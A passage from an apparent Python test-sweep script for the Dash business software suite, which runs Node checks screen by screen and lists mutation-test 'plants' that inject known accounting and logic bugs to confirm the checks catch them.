    lines = [l for l in r.stdout.splitlines() if l.startswith('i667:')] or ['i667: no output ' + r.stderr.strip()[-300:]]; print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i669(root, base, out):
    """Item 669: bookings brought in from the Microsoft Bookings log, service lengths kept, and booking links that open a real page."""
    r = subprocess.run(['node', os.path.join(HERE, 'i669.js'), base + '/'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i669:')] or ['i669: no output ' + r.stderr.strip()[-300:]]; print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []



def i670(root, base, out):
    """Item 670: bookkeeping is part of Dash Books, with no separate area, and every ledger screen still opens."""
    r = subprocess.run(['node', os.path.join(HERE, 'i670.js'), base + '/'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i670:')] or ['i670: no output ' + r.stderr.strip()[-300:]]; print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []




def i666(root, base, out):
    """Item 666: the top seat reads Owner in every Dash app, and the owner holds every Dash Ascend screen an admin holds."""
    r = subprocess.run(['node', os.path.join(HERE, 'i666.js'), base + '/'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i666:')] or ['i666: no output ' + r.stderr.strip()[-300:]]; print('\n'.join(lines))
    return [l[:600] for l in lines] if r.returncode else []


def i665(root, base, out):
    """Item 665: Dash Growth, Dash Legal and the leader notes stand alone: every screen in every role, who reads what, the refusals, a course
    graded, a match taken to its certificate, a deletion, a signed-in run on a fake Dash Core, and no price on the Mentorship page."""
    r = subprocess.run(['node', os.path.join(HERE, 'i665.js'), base + '/'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith(('i665:', 'FAULT'))] or ['i665: no output ' + r.stderr.strip()[-300:]]
    lines = [l.replace('FAULT ', 'i665: ') for l in lines]; print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i661(root, base, out):
    """Item 661: the project charts, the operations ladder, seats by company size, the leader tools and the session topics by known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'i661.js'), base, out + '/i661.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i661:')] or ['i661: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i658(root, base, out):
    """Item 658: the leader's toolkit, the contingency reserve, Projects and the reading list by known answer: Dash Ascend refuses feedback
    with a part missing and shows the three parts to the person; a conversation sheet stays with its writer, names a fact with no date and a
    loaded word, sends a health topic to HR first and carries only the agreed actions into a one-to-one; in Dash Raptor a reserve reads set
    aside, used and left, names one running low and one overdrawn, and the risk screen counts the changes raised on the register; the
    standalone's Projects refuses Done with a step open and names a late step and an overrun; both reading lists are the same list."""
    r = subprocess.run(['node', os.path.join(HERE, 'i658.js'), base, out + '/i658.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i658:')] or ['i658: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i649(root, base, out):
    """Item 649: revenue follow-ups, the Sunday CEO reset, repeat-job runbooks, the skills register, the offer ladder and playbook paths by
    known answer: in Dash Raptor each screen opens under its name and reads back the line saved (an unanswered inbound, the bottleneck and
    Monday staged, steps out of eight, a 4-of-4 skill, empty ladder steps and an offer with no next step, a method with no proof or price);
    Dash Growth, Learning and Development and Mentorship name the same gaps on Today; the Dash Raptor standalone reads a new lead on
    Follow-ups and Log it clears it; Dash Publishing names a title launching with nobody on its email list and counts the voice sheet."""
    r = subprocess.run(['node', os.path.join(HERE, 'i649.js'), base, out + '/i649.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i649:')] or ['i649: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i627(root, base, out):
    """Item 627: the year plan by known answer: in Dash Raptor a plan with every step on file reads 6 and one with only a vision reads 1 with
    each gap named, an overdue check, a missing check date, a vision with no measured goal, goals with no vision, a priority with no reason,
    a loose goal and an obstacle with no response are each named, and the audit trail carries the event; Dash Ascend's Year plan screen
    refuses a priority with no reason, counts the plan out of six, asks on My week, records a check and shows the manager the team;
    Dash Mentorship names a vision with no 90-day goal and an obstacle with no response; Learning and Development carries the course."""
    r = subprocess.run(['node', os.path.join(HERE, 'i627.js'), base, out + '/i627.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i627:')] or ['i627: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i624(root, base, out):
    """Item 624: the handoff-brief and people-practice fields in the Dash family by known answer: Dash Growth works the fit score from
    the factors (10 points is 5, 3 points is 2, a rule-out is 1, unread shows none) and names a score-5 prospect with no touch;
    Dash Mentorship names actions not sent in writing; Dash Legal names the three pressure-test faults and a line with no one
    responsible; the customer Dash Raptor names a touch due; the Portal task takes its role fields; Dash Ascend carries the loop."""
    r = subprocess.run(['node', os.path.join(HERE, 'i624.js'), base, out + '/i624.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i624:') or l.startswith('  ')] or ['i624: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i623(root, base, out):
    """Item 623: one-to-ones, the RACI matrix by activity, succession depth and the STOP link by known answer: a full one-to-one scores 10
    and an empty one 0, an overdue next date is named, two Accountable names and a missing Responsible are named, stated depth is read
    against realistic depth, a STOP off the do-not-contact list is named, and the audit trail carries the events."""
    r = subprocess.run(['node', os.path.join(HERE, 'i623.js'), base + 'index.html', out + '/i623.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i623:')] or ['i623: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i622(root, base, out):
    """Item 622: the outbound sequence in Dash Raptor by known answer: the six screens open clean, 10 points is score 5 on S5, a rule-out forces
    score 1, an unread factor scores 1, a logged touch moves the step and the next touch date, a Sunday rolls to Monday, a STOP is final,
    a bounce keeps the call track, a reply stops the sequence, seven touches park S4 with a revive date, and each event is on the audit trail."""
    r = subprocess.run(['node', os.path.join(HERE, 'i622.js'), base + 'index.html', out + '/i622.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i622:')] or ['i622: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i560(root, base, out):
    """Item 560: Dash Raptor · A World-Class ERP Software Program by known answer: the product name on the tab and the sidebar, the Chair's
    menu order, the Rulebook seed and Ask the Brain with its source, fix once in the Brain Log and the Friday check, the firm decision
    ballot at the 46.5 line, the approval matrix gap, the standard Finance Calendar, a MACRS first year, the chart kit, every new screen
    clean and 390 px holding."""
    r = subprocess.run(['node', os.path.join(HERE, 'i560.js'), base + 'index.html', out + '/i560.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i560:')] or ['i560: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[1:] or lines] if r.returncode else []

def i598(root, base, out):
    """Item 598: the Dash Legal header between Books and People and the in-house gap registers, by known answer through their own forms:
    ownership totaling 100%, a past-due annual report, premiums added, a 50% win rate, a worked placement fee with no invoice flagged,
    incomplete W-2 paperwork, work started on an unsigned change, approved leave days; every new screen clean and 390 px holding."""
    r = subprocess.run(['node', os.path.join(HERE, 'i598.js'), base + 'index.html', out + '/i598.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i598:')] or ['i598: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[1:] or lines] if r.returncode else []

def i599(root, base, out):
    """Item 599: the CEPO Office, Dash Legal's compliance register, reports and succession and the Executive Recruiting additions in the
    House, by known answer: every new screen clean, Florida verified 9 of 14 at official sources, the federal baseline 9 of 15, the 22
    reports and the CEPO office seeded, Excite worked from skill-will, eNPS 50 from a survey of six and no result from one of three,
    offer acceptance and a 20-of-25 scorecard, a role with no ready successor flagged, a lasting VRIO advantage, a search held at a Blind
    licensing line, the people measures reading eNPS from the registers; and Dash Ascend's twelve people screens (sweep/ascend599.js)."""
    faults = []
    r = subprocess.run(['node', os.path.join(HERE, 'i599.js'), base + 'index.html', out + '/i599.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i599:')] or ['i599: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    if r.returncode: faults += [l[:600] for l in lines[1:] or lines]
    r = subprocess.run(['node', os.path.join(HERE, 'ascend599.js'), base], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('ascend599:')] or ['ascend599: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    if r.returncode: faults += [l[:600] for l in lines[:-1] or lines]
    return faults

def i598b(root, base, out):
    """Item 598: Dash Ascend's Hiring, Benefits and Paperwork screens and the learning record by known answer (sweep/ascend598.js), and the
    website lead-capture form on a stand-in client site (sweep/capture598.js)."""
    faults = []
    for js, tag in (('ascend598.js', 'ascend598:'), ('capture598.js', 'capture598:')):
        r = subprocess.run(['node', os.path.join(HERE, js), base], capture_output=True, text=True)
        lines = [l for l in r.stdout.splitlines() if l.startswith(tag)] or [tag + ' no output ' + r.stderr.strip()[-300:]]
        print('\n'.join(l[:600] for l in lines))
        if r.returncode: faults += [l[:600] for l in lines[:-1] or lines]
    return faults

def strategy(root, base, out):
    """Item 550 Pass 3: the Strategy chain, by known answer. The firm book opens on its own chain; a priority with no initiative, an action
    with no owner or date, an overdue action, a goal with no number and six priorities are each flagged, on the screen, on Today and in the
    Brain; Done clears an overdue action; the chain survives a reload; a customer book's one-pager reads Empty; 390 px holds."""
    r = subprocess.run(['node', os.path.join(HERE, 'strategy.js'), base + 'index.html', out + '/strategy.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('strategy:')] or ['strategy: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def stake(root, base, out):
    """Item 556: the stakeholder map, SWOT with evidence and the quarterly strategy review, by known answer. The grid places each person
    from power and interest; a Manage closely person touched 20 days ago is due on the screen, on Today and in the Brain, and Touched today
    clears all three; a SWOT point with no evidence reads Blind; three answers read 3 of 10 and a review dated 100 days ago reads overdue;
    the Strategy one-pager carries both; a customer book reads Empty; 390 px holds."""
    r = subprocess.run(['node', os.path.join(HERE, 'stake.js'), base + 'index.html', out + '/stake.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('stake:')] or ['stake: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def demo(root, base, out):
    """Item 553 Pass 9: the demo book opens from the customer set-up card in its own store, reads its known answer through Dash's own
    journal writer (cash $45,615, net $20,615, the trial balance ties), survives a reload, says it is a demo and touches no other book."""
    r = subprocess.run(['node', os.path.join(HERE, 'demo.js'), base + 'index.html', out + '/demo.json'], capture_output=True, text=True)
    L = r.stdout.strip().splitlines(); print((L or [r.stderr.strip()[-200:] or 'demo: no output'])[-1][:400])
    return [x for x in L if x.startswith('demo: ') and 'fault(s)' not in x and 'opens in its own store' not in x] or (['demo: no output'] if r.returncode else [])

def vmode(root, base, out):
    """Item 553 Passes 6 and 7: Simple folds every card past the fourth behind one button that names the count, Advanced folds none, the
    choice survives a reload, and Trace figures opens on a card by click and by keyboard, naming the card's source or saying Blind."""
    r = subprocess.run(['node', os.path.join(HERE, 'vmode.js'), base + 'index.html', out + '/vmode.json'], capture_output=True, text=True)
    L = r.stdout.strip().splitlines(); print((L or [r.stderr.strip()[-200:] or 'vmode: no output'])[-1][:500])
    return [x for x in L if x.startswith('vmode: ') and 'fault(s)' not in x and 'folds and unfolds' not in x] or (['vmode: no output'] if r.returncode else [])

def bellaall(root, base, out):
    """Item 553 Pass 7: Bella reaches every screen with no gap. Every titled screen, standalone and twin is asked "open <title>" on the firm
    book, every screen a customer book carries is asked through that book's own Ask control, and a customer book's answers come from that
    book alone, with no firm figure or client in them."""
    faults = []
    for mode in ('', 'customer'):
        r = subprocess.run(['node', os.path.join(HERE, 'bellaall.js'), base + 'index.html', out + '/bellaall' + mode + '.json'] + ([mode] if mode else []), capture_output=True, text=True)
        L = r.stdout.strip().splitlines(); print((L or [r.stderr.strip()[-200:] or 'bellaall: no output'])[-1][:400])
        faults += [x for x in L if x.startswith('bellaall: ') and 'fault(s)' not in x and 'every one of' not in x] or (['bellaall: no output' + (' (customer)' if mode else '')] if r.returncode else [])
    return faults

def roundtrip(root, base, out):
    """Item 553 Pass 9: the firm book leaves and comes back whole through Dash's own Back up and Restore controls, a restore replaces the
    book rather than merging into it, and a file that is not a Dash backup changes nothing."""
    r = subprocess.run(['node', os.path.join(HERE, 'roundtrip.js'), base + 'index.html', out + '/roundtrip'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'roundtrip: no output'])[-1][:500])
    return [x for x in r.stdout.strip().splitlines() if x.startswith('roundtrip: ') and 'fault(s)' not in x and 'leaves and returns whole' not in x] or (['roundtrip: no output'] if r.returncode else [])

def philosophy(root, base, out):
    """Chair, 13 Dec 2026: the Dash philosophy bar reads its two tabs, opens each reading, its links open their screens, and the Dash family carries seven Open the app links."""
    r = subprocess.run(['node', os.path.join(HERE, 'philosophy.js'), base + 'index.html'], capture_output=True, text=True)
    lines = [x for x in r.stdout.strip().splitlines() if x.startswith('philosophy: ')]
    print((lines or [r.stderr.strip()[-200:] or 'philosophy: no output'])[-1][:500])
    return [x for x in lines if 'fault(s)' not in x] or (['philosophy: no output ' + r.stderr.strip()[-200:]] if r.returncode else [])

def ascend(root, base, out):
    """Item 574: Dash Ascend, the standalone with its own sign-in, by known answer on the sample company and on a stand-in sign-in library.
    The database's own access rules are proved separately in dash-api supabase/test_004.sh."""
    r = subprocess.run(['node', os.path.join(HERE, 'ascend.js'), base], capture_output=True, text=True)
    lines = [x for x in r.stdout.strip().splitlines() if x.startswith('ascend: ')]
    print((lines or [r.stderr.strip()[-200:] or 'ascend: no output'])[-1][:500])
    return [x for x in lines if 'fault(s)' not in x] or (['ascend: no output ' + r.stderr.strip()[-200:]] if r.returncode else [])

def publishing(root, base, out):
    """Item 576: Dash Publishing, the standalone with its own sign-in (Dash Publishing LLC, kept outside the Dash Raptor by Rulebook MB19),
    by known answer on the sample house and on a stand-in sign-in library. The database's access rules are proved in dash-api
    supabase/test_006.sh."""
    r = subprocess.run(['node', os.path.join(HERE, 'publishing.js'), base], capture_output=True, text=True)
    lines = [x for x in r.stdout.strip().splitlines() if x.startswith('publishing: ')]
    print((lines or [r.stderr.strip()[-200:] or 'publishing: no output'])[-1][:500])
    return [x for x in lines if 'fault(s)' not in x] or (['publishing: no output ' + r.stderr.strip()[-200:]] if r.returncode else [])

def products(root, base, out):
    """Item 586: every Dash customer product on dash-product.js (Dash Core), by known answer on its sample company: the rail, Needs you,
    the figures, Jump to, a record page held in the address and after a reload, Add then two-click Remove, the worst stored place, the
    member and guest views, 390 px, a label on every control and axe in both themes. The database's rules are proved in dash-api
    supabase/test_013.sh and test_014.sh. The list is sweep/products.json."""
    faults = []
    for page, ans in json.load(open(os.path.join(HERE, 'products.json'))):
        r = subprocess.run(['node', os.path.join(HERE, 'product.js'), base, page, os.path.join(HERE, ans)], capture_output=True, text=True)
        lines = [x for x in r.stdout.strip().splitlines() if x.startswith(page + ': ') or x.startswith('  ')]
        print((lines or [r.stderr.strip()[-200:] or page + ': no output'])[0][:500])
        if r.returncode: faults += [page + ': ' + ' | '.join(x.strip() for x in lines)[:900]] if lines else [page + ': no output ' + r.stderr.strip()[-200:]]
    return faults

def staletab(root, base, out):
    """Item 573: two tabs on one firm book. The older tab refuses to write over the newer book, says so, writes no autosave,
    a reload reads the newer book, and a single tab still saves its own change (the live loss of 12 Dec 2026)."""
    r = subprocess.run(['node', os.path.join(HERE, 'staletab.js'), base + 'index.html', out + '/staletab'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'staletab: no output'])[-1][:500])
    return [x for x in r.stdout.strip().splitlines() if x.startswith('staletab: ') and 'fault(s)' not in x and 'refuses to write' not in x] or (['staletab: no output'] if r.returncode else [])

def frx554(root, base, out):
    """Item 554 Pass 1: Dash Fractionals carries the seven seats: six ruled on 9 Dec 2026 and the Chief of Staff on 23 Dec 2026 (CRO, CMO, COO, CFO, CHRO, CTO, COS),
    by known answer: the hub chips, eight parts on every workspace, five problems in the CIO and CPO cold reads, Blind and never 0 on a fresh
    book, the retired CRO, CSO and CLO addresses opening the hub with the ruling, the forms that moved to the CEO and CFO, the catalog family,
    and no Fractionals screen saying nine, eight or six seats."""
    r = subprocess.run(['node', os.path.join(HERE, 'frx554.js'), base + 'index.html', out + '/frx554.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('frx554:')] or ['frx554: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def install(root, base, out):
    """Item 547: every standalone installs as its own app (manifest, sized PNG icons, sw.js in control, Chrome's own installability check,
    proved able to fail on a page with no manifest), and Dash Mentorship's matching and calendar read their records by known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'install.js'), base, out + '/install.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('install:')] or ['install: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []   # every fault on its own line, so none is cut off (Item 547 Pass 2)

def phone(root, base, out):
    """Item 540: Dash on a phone, one link. At 390 px no screen read scrolls sideways or runs off the edge, no text is under 11 px,
    no button is under 32 px, wide tables turn to cards, and the header and Continue bar stay compact; at 1400 px nothing changes."""
    r = subprocess.run(['node', os.path.join(HERE, 'phone.js'), base + 'index.html', out + '/phone.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'phone: no output'])[-1][:900])
    return [(r.stdout.strip().splitlines() or ['phone: no output'])[-1][:900]] if r.returncode else []

def selects(root, base=None, out=None):
    """Item 531: Firefox, Safari and older Chrome drop unknown tags inside <select> while parsing, so a template loop there leaves an empty
    list. Every <select> holding a template tag must use the parse-safe sc-raw-select."""
    import re
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    bad = [m.group(1)[:60] for m in re.finditer(r'<select\b([^>]*)>(.*?)</select>', src, re.S) if '<sc-' in m.group(2)]
    print('selects: %d drop-downs hold a template tag inside a plain select' % len(bad))
    return ['selects: a plain select holds a template loop, which Firefox, Safari and older Chrome empty: ' + bad[0]] if bad else []

def swallowed(root, base=None, out=None):
    """Item 527 repair: a // comment placed in the middle of a line comments out the code after it, and the page still parses. No line of the
    app's logic may carry code after a // comment."""
    import re
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    i = src.find('<script type="text/x-dc"'); code = src[src.find('>', i) + 1:src.find('</script>', i)]
    pat = re.compile(r'[;})]\s*//[^\n]*?[;}]\s*(const|let|var|return|if|for|this\.)\b')
    bad = [(n + 1, l[max(0, pat.search(l).start() - 30):pat.search(l).start() + 90]) for n, l in enumerate(code.split('\n')) if pat.search(l)]
    print('swallowed: %d line(s) carry code after a // comment' % len(bad))
    return ['swallowed: line %d of the logic carries code after a // comment, so that code never runs: %s' % bad[0]] if bad else []

def ledger(root, base, out):
    """Item 527 Batch 3 Pass 7: revenue recognition ties to the ledger; depreciation reads its gap against 1590, posts in one press and ties. By known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'ledger.js'), base + 'index.html', out + '/ledger.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'ledger: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['ledger: no output'])[-1][:600]] if r.returncode else []

def bella(root, base, out):
    """Item 500: Bella finds screens by title and by two words, and answers money questions with known results."""
    r = subprocess.run(['node', os.path.join(HERE, 'bella.js'), base + 'index.html', out + '/bella.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'bella: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['bella: no output'])[-1][:600]] if r.returncode else []

def _standalone_issues(path):
    """Item 535: one line for every issue the standalone step recorded, so a failed run names the page, the control and the fault in its own log."""
    try:
        out = []
        for x in json.load(open(path, encoding='utf-8')):
            if x.get('status') != 200: out.append('standalone issue: %s · the page answered %s' % (x.get('page'), x.get('status')))
            for e in x.get('loadErrors') or []: out.append('standalone issue: %s · on load · %s' % (x.get('page'), str(e)[:300]))
            for i in x.get('issues') or []: out.append('standalone issue: %s · %s · %s' % (x.get('page'), i.get('lb'), str(i.get('err') or i.get('errors'))[:300]))
        return out
    except Exception as e: return ['standalone issue: the report could not be read (%s)' % e]

def sweep(root, quick=False, ceo=True, navonly=False):
    out = tempfile.mkdtemp(prefix='sweep-'); faults = []
    n, missing = links(root); print('links: %d local targets, %d missing %s' % (n, len(missing), missing))
    faults += ['missing link target ' + m for m in missing]
    srv, base = serve(root)
    try:
        if navonly: return names(root) + homes(root, base, out) + ballot(root, base, out) + speed(root, base, out) + nerve(root, base, out) + bella(root, base, out) + books(root, base, out) + decide(root, base, out) + crm(root, base, out) + phone(root, base, out) + install(root, base, out) + ask(root, base, out) + talent(root, base, out) + strategy(root, base, out) + stake(root, base, out) + board559(root, base, out) + i560(root, base, out) + i622(root, base, out) + i623(root, base, out) + i624(root, base, out) + i627(root, base, out) + i660(root, base, out) + i661(root, base, out) + i663(root, base, out) + i664(root, base, out) + i665(root, base, out) + i666(root, base, out) + i667(root, base, out) + i669(root, base, out) + i670(root, base, out) + i658(root, base, out) + i649(root, base, out) + i650(root, base, out) + i651(root, base, out) + i652(root, base, out) + i598(root, base, out) + i598b(root, base, out) + i599(root, base, out) + frx554(root, base, out) + roundtrip(root, base, out) + staletab(root, base, out) + ascend(root, base, out) + publishing(root, base, out) + products(root, base, out) + bellaall(root, base, out) + vmode(root, base, out) + demo(root, base, out) + erp552(root, base, out) + i553(root, base, out) + bella40(root, base, out) + ar553(root, base, out) + ledger(root, base, out) + selects(root) + swallowed(root) + grounds(root, base, out) + brainmap(root, base, out) + finset(root, base, out) + living(root, base, out) + perf(root, base, out) + rendermem(root, base, out) + firstload(root) + numfmt(root, base, out) + roster(root) + carries(root) + mentorcat(root) + statutory(root) + rulings(root) + banking(root) + books0(root) + typedrows(root) + retired(root) + navmap(root) + nav(root, base, out) + signals(root, base, out) + deadbtn(root, base, out) + a11y(root, base, out) + a11y(root, base, out)
        faults += forwarders(root) + philosophy(root, base, out)   # Item 593: the launcher standalones are retired; the six products are swept in products()
        if ceo:
            r = subprocess.run(['node', os.path.join(HERE, 'ceo_excel.js'), base + 'index.html', out + '/ceo'] + (['--quick'] if quick else []), capture_output=True, text=True)
            print('\n'.join(l for l in r.stdout.splitlines() if not l.endswith('| ok')) or 'CEO screens: all ok')
            if r.returncode: faults.append('CEO sweep reported faults (see ceo.json)')
            bad = opens(glob.glob(out + '/ceo/*.xlsx')); faults += ['CEO export will not open: %s %s' % b for b in bad]
            print('CEO exports opened: %d, faults %d' % (len(glob.glob(out + '/ceo/*.xlsx')) - len(bad), len(bad)))
            faults += names(root) + homes(root, base, out) + ballot(root, base, out) + speed(root, base, out) + nerve(root, base, out) + bella(root, base, out) + books(root, base, out) + decide(root, base, out) + crm(root, base, out) + phone(root, base, out) + install(root, base, out) + ask(root, base, out) + talent(root, base, out) + strategy(root, base, out) + stake(root, base, out) + board559(root, base, out) + i560(root, base, out) + i622(root, base, out) + i623(root, base, out) + i624(root, base, out) + i627(root, base, out) + i660(root, base, out) + i661(root, base, out) + i663(root, base, out) + i664(root, base, out) + i665(root, base, out) + i666(root, base, out) + i667(root, base, out) + i669(root, base, out) + i670(root, base, out) + i658(root, base, out) + i649(root, base, out) + i650(root, base, out) + i651(root, base, out) + i652(root, base, out) + i598(root, base, out) + i598b(root, base, out) + i599(root, base, out) + frx554(root, base, out) + roundtrip(root, base, out) + staletab(root, base, out) + ascend(root, base, out) + publishing(root, base, out) + products(root, base, out) + bellaall(root, base, out) + vmode(root, base, out) + demo(root, base, out) + erp552(root, base, out) + i553(root, base, out) + bella40(root, base, out) + ar553(root, base, out) + ledger(root, base, out) + selects(root) + swallowed(root) + grounds(root, base, out) + brainmap(root, base, out) + finset(root, base, out) + living(root, base, out) + perf(root, base, out) + rendermem(root, base, out) + firstload(root) + numfmt(root, base, out) + roster(root) + carries(root) + mentorcat(root) + statutory(root) + rulings(root) + banking(root) + books0(root) + typedrows(root) + retired(root) + navmap(root) + nav(root, base, out) + signals(root, base, out) + deadbtn(root, base, out) + a11y(root, base, out)
    finally: srv.shutdown()
    return faults

def books_plants(shard=None, names=False, only=None):
    """Item 527 Batch 2: each Books plant on its own copy, read by the books step alone. Returns {plant: caught}.
    Item 533: shard=(i, n) runs every n-th plant from the i-th, so n shares together run each plant once; names=True returns the plant names and runs nothing."""
    sys.path.insert(0, ROOT); from codec import decode, encode
    P = [('store', "static get STORE() { return Component.BOOKMODE === 'customer' ? (Component.DEMO ? 'dashbooks.demo.v1' : Component.COMPANY === 1 ? 'dashbooks.customer.v1' : 'dashbooks.customer.co' + Component.COMPANY + '.v1') : 'dashrite.book.v8'; }", "static get STORE() { return 'dashrite.book.v8'; }", 'stored under the firm key'),
         ('parity', ".concat(navSpec.filter(g => g[0] === 'Books' || g[0] === 'Books · Money in & out'))", ".concat(navSpec.filter(g => g[0] === 'Books'))", 'books: parity, one-sided Books screens: firm only [retainers, invoices'),
         ('match', "Math.abs((Number(p.signed) || 0) - l.amount) <= 0.01", "Math.abs((Number(p.signed) || 0) - l.amount) <= -1", 'books: after Add to the book, 3 lines remain unmatched'),
         ('batch', "if (Math.abs(d - c) >= 0.005) e.bad.push(", "if (false) e.bad.push(", 'wanted 1 posted, 1 skipped'),
         ('fx', "const jeUsd = Math.round(jeAmt * jeRate * 100) / 100;", "const jeUsd = jeAmt;", 'books: the EUR entry posts $100.00'),
         ('cons', "const st0 = c.n === _coN ? s : c.data;", "const st0 = c.n === _coN ? s : null;", 'books: a company is left out of the consolidation'),
         ('first', "if (!String(x.firstAction || '').trim()) { this.flash('Name the first action. No decision is recorded without one.'); return; }", "", 'decide: a decision with no first action was recorded'),
         ('focus', "else if (yr < 2027 && Number(q[0]) > 0) { tgt = Number(q[0]);", "else if (yr < 2027 && Number(q[0]) > 0) { tgt = 500000;", 'decide: the focus result reads'),
         ('rpm', "rpmNote: (!!String(o.purpose || '').trim() &&", "rpmNote: (true &&", 'decide: an objective with an action and no purpose reads'),
         ('wins', "if (RF.length >= 3) out.push(", "if (RF.length >= 1) out.push(", 'decide: the Outcome lane lists a third referral'),
         ('model', "yes(Number(s.setAside) > 0, 'funded'", "yes(Number(s.setAside) >= 0, 'funded'", 'decide: the Books model reads the tax set-aside'),
         ('loyal', "const blind = !sc.length;", "const blind = false;", 'decide: the loyalty reading is'),
         ('revtie', "const ledRev = -coa.filter(", "const ledRev = coa.filter(", 'ledger: after one $1,000 invoice is sent and paid, revenue recognition reads'),   # Item 544: the plant is read on the invoice written through the app's writers
         ('deppost', "[{ account: '6400', debit: amt, credit: 0 }, { account: '1590', debit: 0, credit: amt }]", "[{ account: '6400', debit: 0, credit: amt }, { account: '1590', debit: amt, credit: 0 }]", 'ledger: after posting, depreciation reads'),
         ('ident', "bkFirm: Component.BOOKMODE !== 'customer',", "bkFirm: true,", 'ledger: the customer book shows DashRite identity'),
         ('bookfile', "savedAt: new Date().toISOString(), data: st }", "savedAt: new Date().toISOString(), data: {} }", 'ledger: the book file does not carry the book'),
         ('internal', "if (Component.BOOKMODE === 'customer') { v.isBrnHubRead = false;", "if (false) { v.isBrnHubRead = false;", 'ledger: the customer book shows an internal Dash feature'),
         ('homes9', "['Tax', 'ph-folder', ['taxguide', 'yeartax']]", "['Year-end & tax', 'ph-folder', ['taxguide', 'yeartax']]", 'ledger: the firm book shows the Books homes'),
         ('firstcat', "this.setState(st => (st && st.locked) ? null : this._i463Merge(st));", "void 0;", 'ledger: a brand-new book opened at the catalog does not list'),
        ('heldrep', "const _suO = _cust ? led.filter(", "const _suO = _cust ? 125 + led.filter(", 'ledger: a customer report shows what is not the customer book'),   # Item 548: Startup & allowances is released, so the plant now puts the firm's $125 filing back into a customer's report
        ('reopen', "merged.view = (() => { try { const h = this._hashRead();", "merged.view = 'dash'; void (() => { try { const h = this._hashRead();", 'ledger: a saved firm book opened at the catalog address shows dash'),
